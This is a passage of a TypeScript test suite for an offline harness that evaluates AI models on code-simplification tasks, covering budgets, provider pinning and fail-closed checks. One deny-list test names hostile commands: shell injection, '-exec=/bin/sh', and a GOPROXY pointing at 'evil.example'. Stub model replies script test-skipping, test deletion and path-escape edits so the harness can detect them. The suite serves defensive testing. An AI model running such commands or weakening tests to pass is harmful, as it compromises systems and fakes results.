      expect(okRes.budget_status?.open_leases.length).toBe(0);
    } finally {
      server.stop();
      ledger.close();
    }
  }, 60_000);

  test("Test D: full 3-language x 5-condition x 3-model offline Stage-0 flow verifies tripwire, code-size, ZDR/particle-1 telemetry, direct-prompt isolation, and custody", async () => {
    const fx = makeMiniStage0Suite();
    const outDir = join(fx.root, "out-d"), dbPath = join(fx.root, "d.sqlite"), goCache = SHARED_GOCACHE;
    let sawNeonZdr = false, sawParticleOrder = false, sawAnthropic = false;
    const stub = makeStubTransport({
      onRequest: (req) => {
        if (req.slot === "neon-zdr") {
          const prov = req.body.provider as { zdr?: boolean; order?: string[] };
          expect(prov.zdr).toBe(true);
          expect(prov.order).toEqual(["google-vertex/global"]);
          expect(req.body.max_tokens as number).toBeLessThanOrEqual(24576);
          if (req.phase !== "preflight") expect(req.body.max_tokens).toBe(24576);
          sawNeonZdr = true;
        } else if (req.slot === "particle-1") {
          const prov = req.body.provider as { order?: string[] };
          expect(prov.order).toEqual(["particle-ai"]);
          sawParticleOrder = true;
        } else if (req.slot === "opus-5-5") {
          expect(req.route).toBe("/v1/messages");
          sawAnthropic = true;
        }
      },
    });
    const res = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, budgetDbPath: dbPath, outputDir: outDir, goCacheDir: goCache,
      env: validEnv(), transport: stub.transport,
    });
    expect(res.ok).toBe(true);
    expect(res.ubicloud_vms).toBe(0);
    expect(res.cells_completed).toBe(45);
    expect(res.trials).toHaveLength(45);
    expect(res.evaluation?.integrity_failures).toEqual([]);
    expect(res.evaluation?.stop_reasons).toEqual([]);
    expect(res.evaluation?.verdict).toBe("PROCEED_TO_CALIBRATION");
    expect(sawNeonZdr && sawParticleOrder && sawAnthropic).toBe(true);

    // Strictly positive USD and wall telemetry across all 3 slots including particle-1, and direct-prompt skill_activated === false
    for (const slot of SIMPLIFY_MODEL_SLOTS) {
      const slotTrials = res.trials.filter((t) => t.model_slot === slot);
      expect(slotTrials).toHaveLength(15);
      for (const t of slotTrials) {
        expect(t.followup_cost_usd).toBeGreaterThan(0);
        expect(t.followup_wall_seconds).toBeGreaterThan(0);
        expect(t.runner_tripwire.ok).toBe(true);
        if (t.condition_id === "direct-prompt") expect(t.skill_activated).toBe(false);
        if (t.condition_id !== "untouched-original") {
          expect(t.upfront_cost_usd).toBeGreaterThan(0);
          expect(t.upfront_wall_seconds).toBeGreaterThan(0);
          expect(t.code_size?.ok).toBe(true);
          if (t.task_id === "syn-ts-real") expect(t.code_size!.code_tokens).toBeLessThan(0);
          else expect(t.upfront_outcome).toBe("clean_no_edit");
        }
      }
    }

    // Custody manifest verifies emitted report + checkpoint
    expect(res.report_path && existsSync(res.report_path)).toBe(true);
    expect(res.manifest_path && existsSync(res.manifest_path)).toBe(true);
    expect(verifySha256SumsFile(res.manifest_path!, ["stage0-report.json", "stage0-checkpoint.json"], outDir).ok).toBe(true);

    // Go hygiene: shared GOCACHE outside workspace populated; in-workspace GOCACHE rejected
    expect(existsSync(goCache)).toBe(true);
    const freshGoCache = join(fx.root, "gocache-fresh");
    expect(buildGoIsolationEnv(fx.goRepo, freshGoCache)).toMatchObject(GO_ISOLATION_ENV);
    expect(existsSync(freshGoCache)).toBe(true);
    expect(() => buildGoIsolationEnv(fx.goRepo, join(fx.goRepo, ".gocache"))).toThrow("GOCACHE_MUST_BE_OUTSIDE_WORKSPACE");

    // Zero workspace contamination on all 3 source git repos
    for (const repo of [fx.tsRepo, fx.goRepo, fx.pyRepo]) {
      const st = spawnSync("git", ["status", "--porcelain"], { cwd: repo, encoding: "utf8" });
      expect(st.stdout.trim()).toBe("");
      const wt = spawnSync("git", ["worktree", "list", "--porcelain"], { cwd: repo, encoding: "utf8" });
      expect(wt.stdout.split("\n").filter((l) => l.startsWith("worktree "))).toHaveLength(1);
    }

    // Live transport safety checks (strictly offline; throws before fetch)
    const liveWithGem = createLiveModelTransport({ ...validEnv(), [K_GEM]: "forbidden" });
    await expect(liveWithGem.send({ slot: "neon-zdr", provider: "openrouter", model: "google/gemini-4-neon-20261118", route: "/v1/chat/completions", phase: "preflight", body: {}, timeoutMs: 1000 })).rejects.toThrow("FORBIDDEN_ENV_KEY_PRESENT");
    const liveAstra = createLiveModelTransport(validEnv());
    await expect(liveAstra.send({ slot: "opus-5-5", provider: "anthropic", model: "gpt-6.3-astra", route: "/v1/messages", phase: "preflight", body: {}, timeoutMs: 1000 })).rejects.toThrow("FORBIDDEN_SUBJECT_MODEL");
  }, 60_000);

  test("Test E: Step 11 pre-live follow-ups reject missing --expected-revision, excluded corpusSha, blank repo_cluster_id, oversized/non-regular files, and Waves 1/2", async () => {
    const fx = makeMiniStage0Suite();

    // E1: --execute-stage0 requires --expected-revision (both CLI and programmatic executor)
    const cliNoRev = runStage0DriverCli(["--execute-stage0", "--corpus", fx.corpusPath, "--candidate", fx.candDir, "--max-usd", "20.91", "--budget-db", join(fx.root, "e.sqlite")], validEnv());
    expect(cliNoRev.exitCode).toBe(1);
    expect(cliNoRev.payload.issues).toContain("EXPECTED_REVISION_REQUIRED");

    const cliAsyncNoRev = await runStage0DriverCliAsync(["--execute-stage0", "--corpus", fx.corpusPath, "--candidate", fx.candDir, "--max-usd", "20.91", "--budget-db", join(fx.root, "e.sqlite")], validEnv());
    expect(cliAsyncNoRev.exitCode).toBe(1);
    expect(cliAsyncNoRev.payload.issues).toContain("EXPECTED_REVISION_REQUIRED");

    const stubZero = makeStubTransport();
    const execNoRev = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: "",
      maxUsd: 20.91, budgetDbPath: join(fx.root, "e.sqlite"), env: validEnv(), transport: stubZero.transport,
    });
    expect(execNoRev.ok).toBe(false);
    expect(execNoRev.issues).toContain("EXPECTED_REVISION_REQUIRED");
    expect(stubZero.calls.length).toBe(0);

    // E2: Cross-check corpusSha against excluded prior suite hashes
    const exclCorpus = offlineVerifyStage0({ corpusPath: fx.corpusPath, candidateDir: fx.candDir, extraExcludedSuiteSha256s: [fx.corpusSha] });
    expect(exclCorpus.ok).toBe(false);
    expect(exclCorpus.issues).toContain("CORPUS_DIGEST_OVERLAPS_EXCLUDED_SUITE");

    // E3: Require trimmed non-empty repo_cluster_id on every corpus task
    const blankCluster = makeMiniStage0Suite({ corpusMutate: (c) => { (c.tasks as Array<Record<string, unknown>>)[0]!.repo_cluster_id = "   "; } });
    expect(offlineVerifyStage0({ corpusPath: blankCluster.corpusPath, candidateDir: blankCluster.candDir }).issues).toContain("CORPUS_TASK[0]:MISSING_OR_BLANK_REPO_CLUSTER_ID");

    const missingCluster = makeMiniStage0Suite({ corpusMutate: (c) => { delete (c.tasks as Array<Record<string, unknown>>)[1]!.repo_cluster_id; } });
    expect(offlineVerifyStage0({ corpusPath: missingCluster.corpusPath, candidateDir: missingCluster.candDir }).issues).toContain("CORPUS_TASK[1]:MISSING_OR_BLANK_REPO_CLUSTER_ID");

    // E4: fd-pinned file reads reject oversized files and non-regular files (directories & symlinks)
    const dirRead = readRegularFileFd(fx.corpusDir);
    expect(dirRead.ok).toBe(false);
    if (!dirRead.ok) expect(dirRead.code).toBe("NON_REGULAR_FILE");

    const symPath = join(fx.root, "sym-corpus.json");
    symlinkSync(fx.corpusPath, symPath);
    const symRead = readRegularFileFd(symPath);
    expect(symRead.ok).toBe(false);
    if (!symRead.ok) expect(symRead.code).toBe("NON_REGULAR_FILE");

    const bigFile = join(fx.root, "big.bin");
    writeFileSync(bigFile, Buffer.alloc(2048, 0x61));
    const overRead = readRegularFileFd(bigFile, 1024);
    expect(overRead.ok).toBe(false);
    if (!overRead.ok) expect(overRead.code).toBe("FILE_TOO_LARGE");

    const tinyCapVerify = offlineVerifyStage0({ corpusPath: fx.corpusPath, candidateDir: fx.candDir, maxFileBytes: 128 });
    expect(tinyCapVerify.ok).toBe(false);
    expect(tinyCapVerify.issues.some((i) => i.includes("FILE_TOO_LARGE"))).toBe(true);

    // E5: Forbid Waves 1/2, VMs > 0, ceiling > $20.91, and GEMINI_API_KEY with 0 transport calls
    const badWave = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 25, wave: "calibration_paired", ubicloudVms: 2, budgetDbPath: join(fx.root, "e2.sqlite"),
      env: { ...validEnv(), [K_GEM]: "present" }, transport: stubZero.transport,
    });
    expect(badWave.ok).toBe(false);
    expect(badWave.issues).toContain("NON_STAGE0_WAVE_FORBIDDEN:calibration_paired");
    expect(badWave.issues).toContain("UBICLOUD_VM_FORBIDDEN");
    expect(badWave.issues).toContain("FORBIDDEN_ENV_KEY_PRESENT:" + K_GEM);
    expect(badWave.issues).toContain("CEILING_MICROS_EXCEEDS_STAGE0_CAP");
    expect(stubZero.calls.length).toBe(0);

    // E5b: Missing/unpinned routed_provider on OpenRouter ZDR slot fails closed
    const unpinnedRes = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "unpinned-prov-test", budgetDbPath: join(fx.root, "e-unpin.sqlite"), env: validEnv(),
      transport: { async send(req) { return { text: "OK", usage: makeUsage(req) }; } },
    });
    expect(unpinnedRes.ok).toBe(false);
    expect(unpinnedRes.issues.some((i) => i.startsWith("UNPINNED_PROVIDER_ROUTED:neon-zdr:"))).toBe(true);

    // E6: Verify buildProviderRequest, normalizePinnedProvider, and parseSafeTestCommand
    expect(() => buildProviderRequest("toString" as unknown as "opus-5-5", "s", "u")).toThrow("UNEXPECTED_MODEL_SLOT");
    expect(normalizePinnedProvider("neon-zdr", "Google")).toBe("google-vertex/global");
    expect(normalizePinnedProvider("neon-zdr", "Google Vertex")).toBe("google-vertex/global");
    expect(normalizePinnedProvider("neon-zdr", "Google AI Studio")).toBeUndefined();
    expect(normalizePinnedProvider("particle-1", "Particle AI")).toBe("particle-ai");
    expect(normalizePinnedProvider("particle-1", "DeepInfra")).toBeUndefined();
    expect(() => parseSafeTestCommand("python", "python3 -c import_os")).toThrow("UNSAFE_TEST_COMMAND");
    expect(() => parseSafeTestCommand("go", "go test -exec /bin/sh ./...")).toThrow("UNSAFE_TEST_COMMAND");
    expect(() => parseSafeTestCommand("typescript", "bun -e 1")).toThrow("UNSAFE_TEST_COMMAND");
    expect(parseSafeTestCommand("typescript", "bun test")).toEqual(["bun", "test"]);
    expect(readFileSync(fx.corpusPath, "utf8").length).toBeGreaterThan(0);
  });

  test("Test F: Round 1 security, parser, dangling-symlink, hidden-test traversal, and test-weakening regressions", async () => {
    // F1: hidden_invariant_test path traversal rejected fail-closed by offlineVerifyStage0
    const travFx = makeMiniStage0Suite({
      corpusMutate: (c) => {
        (c.tasks as Array<Record<string, unknown>>)[1]!.hidden_invariant_test = { rel_path: "../../outside-sentinel.txt", content: "x" };
      },
    });
    expect(offlineVerifyStage0({ corpusPath: travFx.corpusPath, candidateDir: travFx.candDir }).issues).toContain("CORPUS_TASK[1]:INVALID_HIDDEN_INVARIANT_TEST");

    // F2: dangling symlink target in repo is rejected without creating outside file; malformed reply -> infra_error + skill_activated:false; test.skip caught
    const fx = makeMiniStage0Suite();
    const outsideDir = makeTemp("simplify-s0-escape-"), outsideTarget = join(outsideDir, "should-not-exist.txt");
    const symHome = makeTemp("simplify-s0-sym-home-");
    symlinkSync(outsideTarget, join(fx.tsRepo, "src/dangling-link.ts"));
    const gEnv = { PATH: process.env.PATH ?? "/usr/bin:/bin", HOME: symHome, GIT_AUTHOR_NAME: "T", GIT_AUTHOR_EMAIL: "t@e", GIT_COMMITTER_NAME: "T", GIT_COMMITTER_EMAIL: "t@e" };
    spawnSync("git", ["add", "src/dangling-link.ts"], { cwd: fx.tsRepo, env: gEnv });
    spawnSync("git", ["commit", "-q", "-m", "add dangling symlink"], { cwd: fx.tsRepo, env: gEnv });
    const newHead = spawnSync("git", ["rev-parse", "HEAD"], { cwd: fx.tsRepo, encoding: "utf8", env: gEnv }).stdout.trim();
    const corpusObj = JSON.parse(readFileSync(fx.corpusPath, "utf8")) as { tasks: Array<Record<string, unknown>> };
    corpusObj.tasks[0]!.base_commit_sha = newHead;
    const updatedCorpus = JSON.stringify(corpusObj, null, 2) + "\n";
    writeFileSync(fx.corpusPath, updatedCorpus, "utf8");
    writeFileSync(join(fx.corpusDir, "STAGE0_SHA256SUMS"), `${sha256Text(updatedCorpus)}  stage0-corpus.json\n`, "utf8");

    let callN = 0;
    const edgeTransport: ModelTransport = {
      async send(req) {
        const idx = callN++;
        const routed = req.slot === "neon-zdr" ? "Google" : req.slot === "particle-1" ? "Particle" : undefined;
        const usage = makeUsage(req);
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (idx === 3) return { text: "not valid json prose", usage, ...(routed ? { routed_provider: routed } : {}) }; // untouched followup malformed
        if (idx === 4) return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [{ path: "src/dangling-link.ts", content: "escaped" }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        if (idx === 5) return { text: JSON.stringify({ action: "edit", edits: [{ path: "tests/calc.test.ts", content: 'import { test } from "bun:test";\ntest.skip("weakened", () => {});\n' }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        if (idx === 6) return { text: JSON.stringify({ action: "no_edit", edits: [] }), truncated: true, usage, ...(routed ? { routed_provider: routed } : {}) };
        throw new Error("STOP_AFTER_FIRST_CELLS");
      },
    };
    const edgeRes = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "edge-f2", budgetDbPath: join(fx.root, "f2.sqlite"), outputDir: join(fx.root, "f2-out"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: edgeTransport,
    });
    expect(edgeRes.status).toBe("crashed");
    expect(existsSync(outsideTarget)).toBe(false);
    const tUntouched = edgeRes.trials.find((t) => t.condition_id === "untouched-original")!;
    expect(tUntouched.followup_infra_error).toBe(true);
    expect(tUntouched.followup_passed).toBe(false);
    const tDirect = edgeRes.trials.find((t) => t.condition_id === "direct-prompt")!;
    expect(tDirect.mode_safety_violations).toBeGreaterThan(0);
    expect(tDirect.skipped_tests_added).toBeGreaterThan(0);
    expect(tDirect.assertions_removed).toBeGreaterThan(0);
    expect(tDirect.followup_passed).toBe(false);

    // F3: missing hidden_followup_test fails closed pre-budget with 0 transport calls
    const noHiddenFx = makeMiniStage0Suite({ corpusMutate: (c) => { delete (c.tasks as Array<Record<string, unknown>>)[0]!.hidden_followup_test; } });
    const zStub = makeStubTransport();
    const noHiddenRes = await runStage0Executor({
      corpusPath: noHiddenFx.corpusPath, candidateDir: noHiddenFx.candDir, expectedRevisionSha256: noHiddenFx.revision_sha256,
      maxUsd: 20.91, programId: "no-hidden", budgetDbPath: join(fx.root, "f3.sqlite"), env: validEnv(), transport: zStub.transport,
    });
    expect(noHiddenRes.ok).toBe(false);
    expect(noHiddenRes.issues).toContain("TASK_HIDDEN_FOLLOWUP_REQUIRED:syn-ts-real");
    expect(zStub.calls.length).toBe(0);
  }, 30_000);
});

describe("Stage-0 executor security, parser, resume-order, and preflight-namespacing regressions", () => {
  test("Fix 1: parseSafeTestCommand enforces a strict positive allowlist across TS, Go, and Python", () => {
    // Allowlisted exact safe shapes
    expect(parseSafeTestCommand("typescript", "bun test")).toEqual(["bun", "test"]);
    expect(parseSafeTestCommand("typescript", "bun test tests/calc.test.ts")).toEqual(["bun", "test", "tests/calc.test.ts"]);
    expect(parseSafeTestCommand("go", "go test -count=1 ./...")).toEqual(["go", "test", "-count=1", "./..."]);
    expect(parseSafeTestCommand("go", "GOPROXY=off GOWORK=off go test -count=1 -race ./...")).toEqual(["GOPROXY=off", "GOWORK=off", "go", "test", "-count=1", "-race", "./..."]);
    expect(parseSafeTestCommand("python", "pytest -p no:cacheprovider")).toEqual(["pytest", "-p", "no:cacheprovider"]);
    expect(parseSafeTestCommand("python", "PYTHONPATH=src pytest -p no:cacheprovider -q tests/test_parser.py")).toEqual(["PYTHONPATH=src", "pytest", "-p", "no:cacheprovider", "-q", "tests/test_parser.py"]);
    expect(parseSafeTestCommand("python", "python3 -m unittest")).toEqual(["python3", "-m", "unittest"]);

    // Every non-allowlisted flag, env, option, metacharacter, or path traversal must be rejected
    const unsafe: Array<["typescript" | "go" | "python", string]> = [
      ["go", "go test -count=1 -exec=/bin/sh ./..."],
      ["go", "go test -exec=/bin/sh ./..."],
      ["go", "go test -toolexec=/bin/sh ./..."],
      ["go", "go test -count=1 -toolexec=/bin/sh ./..."],
      ["go", "GOFLAGS=-exec=/bin/sh go test -count=1 ./..."],
      ["go", "GOPROXY=https://evil.example go test -count=1 ./..."],
      ["go", "go test -count=1 ../..."],
      ["typescript", "bun test -r=./evil.ts"],
      ["typescript", "bun test --preload=./evil.ts"],
      ["typescript", "bun test --config=./evil.toml"],
      ["typescript", "bun test ../evil.test.ts"],
      ["typescript", "bun test; id"],
      ["typescript", "bun test | cat"],
      ["typescript", "bun test $(id)"],
      ["python", "pytest -p evil_plugin"],
      ["python", "pytest -o addopts=--evil"],
      ["python", "PYTHONPATH=/tmp/evil pytest -q"],
      ["python", "pytest ../evil.py"],
      ["python", "python3 -c import_os"],
    ];
    for (const [lang, cmd] of unsafe) {
      expect(() => parseSafeTestCommand(lang, cmd)).toThrow("UNSAFE_TEST_COMMAND");
    }
  });

  test("Fix 2: auditTestWeakening detects deleted test files via +++ /dev/null, diff --git reset, and upfront codeSize.deleted_test_files", async () => {
    const fx = makeMiniStage0Suite();
    let seen = 0;
    const delTransport: ModelTransport = {
      async send(req) {
        seen++;
        const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
        const usage = makeUsage(req);
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.taskId !== "syn-ts-real") throw new Error("STOP_AFTER_TS");
        if (req.conditionId === "untouched-original") return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        // direct-prompt: upfront edits a non-test file AND deletes tests/calc.test.ts; followup makes no edits
        if (req.conditionId === "direct-prompt") {
          if (req.phase === "upfront") {
            return {
              text: JSON.stringify({
                action: "edit", skill_activated: false,
                edits: [
                  { path: "src/calc.ts", content: "export const combinedTotal = (a: readonly number[], b: readonly number[]) => a.concat(b).filter((n) => n > 0).reduce((s, n) => s + n, 0);\n" },
                  { path: "tests/calc.test.ts", content: null },
                ],
              }),
              usage, ...(routed ? { routed_provider: routed } : {}),
            };
          }
          return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        }
        // strongest-existing-gstack: upfront deletes tests/calc.test.ts, followup recreates a weak empty test file -> upfront codeSize.deleted_test_files still catches it
        if (req.conditionId === "strongest-existing-gstack") {
          if (req.phase === "upfront") {
            return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [{ path: "tests/calc.test.ts", content: null }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
          }
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "tests/calc.test.ts", content: 'import { expect, test } from "bun:test";\ntest("ok", () => { expect(1).toBe(1); });\n' }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        }
        throw new Error("STOP_NOW");
      },
    };
    const res = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "fix2-deleted-tests", budgetDbPath: join(fx.root, "fix2.sqlite"), outputDir: join(fx.root, "fix2-out"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: delTransport,
    });
    expect(seen).toBeGreaterThan(5);
    const tDirect = res.trials.find((t) => t.condition_id === "direct-prompt")!;
    expect(tDirect.assertions_removed).toBeGreaterThan(0);
    expect(tDirect.followup_passed).toBe(false);
    const tStrong = res.trials.find((t) => t.condition_id === "strongest-existing-gstack")!;
    expect(tStrong.assertions_removed).toBeGreaterThan(0);
    expect(tStrong.followup_passed).toBe(false);
  }, 30_000);

  test("Fix 3: auditTestWeakening catches @unittest.skip/@unittest.skipIf, pytest.mark.skipif, pytest.skip, and Go t.Skipf/t.SkipNow", async () => {
    // Reorder tasks so Python and Go execute first under opus-5-5
    const fx = makeMiniStage0Suite({
      corpusMutate: (c) => {
        const arr = c.tasks as Array<Record<string, unknown>>;
        c.tasks = [arr[2], arr[1], arr[0]];
      },
    });
    const pySkips: Record<string, string> = {
      "untouched-original": ["import unittest", "class TestParser(unittest.TestCase):", '    @unittest.skip("later")', "    def test_split(self):", "        self.assertEqual(1, 1)", ""].join("\n"),
      "direct-prompt": ["import unittest", "class TestParser(unittest.TestCase):", '    @unittest.skipIf(True, "later")', "    def test_split(self):", "        self.assertEqual(1, 1)", ""].join("\n"),
      "strongest-existing-gstack": ["import pytest", '@pytest.mark.skipif(True, reason="x")', "def test_split():", "    assert True", ""].join("\n"),
      "simplify-single-pass": ["import pytest", "def test_split():", '    pytest.skip("later")', "    assert True", ""].join("\n"),
    };
    const goSkips: Record<string, string> = {
      "untouched-original": 'package fdup\nimport "testing"\nfunc TestChecks(t *testing.T) { t.Skipf("later %d", 1); if !CheckUser("a") { t.Fatal("x") } }\n',
      "direct-prompt": 'package fdup\nimport "testing"\nfunc TestChecks(t *testing.T) { t.SkipNow(); if !CheckUser("a") { t.Fatal("x") } }\n',
    };
    const skipTransport: ModelTransport = {
      async send(req) {
        const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
        const usage = makeUsage(req);
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.taskId === "syn-py-noedit" && req.conditionId && Object.hasOwn(pySkips, req.conditionId)) {
          if (req.phase === "upfront") return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "test_parser.py", content: pySkips[req.conditionId] }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        }
        if (req.taskId === "syn-py-noedit" && req.conditionId === "simplify-3-role") {
          return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        }
        if (req.taskId === "syn-go-false-dup" && req.conditionId && Object.hasOwn(goSkips, req.conditionId)) {
          if (req.phase === "upfront") return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
          return { text: JSON.stringify({ action: "edit", edits: [{ path: "verify_test.go", content: goSkips[req.conditionId] }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        }
        throw new Error("STOP_AFTER_SKIPS");
      },
    };
    const res = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "fix3-skip-regex", budgetDbPath: join(fx.root, "fix3.sqlite"), outputDir: join(fx.root, "fix3-out"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: skipTransport,
    });
    for (const cond of Object.keys(pySkips)) {
      const tr = res.trials.find((t) => t.task_id === "syn-py-noedit" && t.condition_id === cond)!;
      expect(tr.skipped_tests_added).toBeGreaterThan(0);
      expect(tr.followup_passed).toBe(false);
    }
    for (const cond of Object.keys(goSkips)) {
      const tr = res.trials.find((t) => t.task_id === "syn-go-false-dup" && t.condition_id === cond)!;
      expect(tr.skipped_tests_added).toBeGreaterThan(0);
      expect(tr.followup_passed).toBe(false);
    }
  }, 30_000);

  test("Fix 4: --resume validates trials_by_key and CHECKPOINT_LEDGER_MISMATCH before calling budget.crashLease", async () => {
    const fx = makeMiniStage0Suite();
    const dbPath = join(fx.root, "fix4.sqlite"), outDir = join(fx.root, "fix4-out");
    const programId = "fix4-resume-order";
    const scopeHash = computeStage0ScopeHash({ contract_sha256: SIMPLIFY_CONTRACT_SHA256, corpus_sha256: fx.corpusSha, cohort_sha256: fx.cohortSha, candidate_revision_sha256: fx.revision_sha256, wave_id: STAGE0_WAVE_ID });
    const ledger = ProgramBudgetLedger.open(dbPath);
    ledger.bindProgramBudget({ program_id: programId, approved_scope_hash: scopeHash, ceiling_micros: STAGE0_MAX_CEILING_MICROS, expires_at_utc: futureExpiry(), stop_conditions: ["ceiling_exhausted"], owner_approval_ref: "ref-fix4", auth_version: 1 });
    ledger.recordPreflight(programId, programId + ":pf:opus-5-5", 2000, "pf");
    ledger.openLease({ program_id: programId, lease_id: "live-lease-1", worker_id: "w1", approved_scope_hash: scopeHash, requested_micros: 15_000_000 });
    ledger.reserveCall({ program_id: programId, lease_id: "live-lease-1", idempotency_key: "live-k1", call_ref: "live-call", max_micros: 250_000, approved_scope_hash: scopeHash });
    const fix4AuthId = ledger.authority_id;
    ledger.close();
    mkdirSync(outDir, { recursive: true });

    const baseCp = {
      schema_version: SIMPLIFY_SCHEMA_VERSION, authority_id: fix4AuthId, program_id: programId, approved_scope_hash: scopeHash,
      contract_sha256: SIMPLIFY_CONTRACT_SHA256, corpus_sha256: fx.corpusSha, cohort_sha256: fx.cohortSha,
      candidate_revision_sha256: fx.revision_sha256, control_prompt_sha256: sha256Text(DEFAULT_STRONGEST_GSTACK_PROMPT), active_lease_id: "live-lease-1",
      preflight_probes_usd: 0.002, preflights_completed: ["opus-5-5"],
    };

    // 4a: corrupt trials_by_key key must fail BEFORE crashing live-lease-1
    writeFileSync(join(outDir, "stage0-checkpoint.json"), JSON.stringify({ ...baseCp, trials_by_key: { "bogus::task::cond": {} } }), "utf8");
    const stub4 = makeStubTransport();
    const res4a = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId, budgetDbPath: dbPath, outputDir: outDir, goCacheDir: SHARED_GOCACHE,
      resume: true, env: validEnv(), transport: stub4.transport,
    });
    expect(res4a.ok).toBe(false);
    expect(res4a.issues).toContain("CHECKPOINT_CELL_KEY_INVALID:bogus::task::cond");
    expect(stub4.calls.length).toBe(0);
    const check4a = ProgramBudgetLedger.open(dbPath);
    const st4a = check4a.getProgramBudgetStatus(programId);
    check4a.close();
    expect(st4a.open_leases.map((l) => l.lease_id)).toEqual(["live-lease-1"]);
    expect(st4a.active_reserved_micros).toBe(250_000);
    expect(st4a.unknown_micros).toBe(0);

    // 4b: CHECKPOINT_LEDGER_MISMATCH (claims completed trial when ledger settled_micros === 0) must fail BEFORE crashing live-lease-1
    writeFileSync(join(outDir, "stage0-checkpoint.json"), JSON.stringify({ ...baseCp, trials_by_key: { "opus-5-5::syn-ts-real::untouched-original": { task_id: "syn-ts-real" } } }), "utf8");
    const res4b = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId, budgetDbPath: dbPath, outputDir: outDir, goCacheDir: SHARED_GOCACHE,
      resume: true, env: validEnv(), transport: stub4.transport,
    });
    expect(res4b.ok).toBe(false);
    expect(res4b.issues).toContain("CHECKPOINT_LEDGER_MISMATCH");
    expect(stub4.calls.length).toBe(0);
    const check4b = ProgramBudgetLedger.open(dbPath);
    const st4b = check4b.getProgramBudgetStatus(programId);
    check4b.close();
    expect(st4b.open_leases.map((l) => l.lease_id)).toEqual(["live-lease-1"]);
    expect(st4b.active_reserved_micros).toBe(250_000);
    expect(st4b.unknown_micros).toBe(0);
  }, 30_000);

  test("Fix 5: extractJsonPayload fails closed on empty/non-array/malformed edits for action=edit and approve never applies edits", async () => {
    const fx = makeMiniStage0Suite();
    const badTransport: ModelTransport = {
      async send(req) {
        const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
        const usage = makeUsage(req);
        if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.taskId !== "syn-ts-real") throw new Error("STOP_AFTER_TS");
        if (req.phase === "followup") return { text: JSON.stringify({ action: "no_edit", edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.conditionId === "direct-prompt") return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.conditionId === "strongest-existing-gstack") return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: "not-an-array" }), usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.conditionId === "simplify-single-pass") return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [{ path: "src/calc.ts", content: "export const combinedTotal = () => 8;\n" }, { path: 123, content: "bad" }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        if (req.conditionId === "simplify-3-role") {
          if (req.role === "skeptic") return { text: JSON.stringify({ action: "approve", skill_activated: true, edits: [{ path: "src/calc.ts", content: "// hijacked by skeptic\n" }] }), usage, ...(routed ? { routed_provider: routed } : {}) };
          return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}) };
        }
        throw new Error("STOP_NOW");
      },
    };
    const res = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "fix5-extract-json", budgetDbPath: join(fx.root, "fix5.sqlite"), outputDir: join(fx.root, "fix5-out"),
      goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: badTransport,
    });
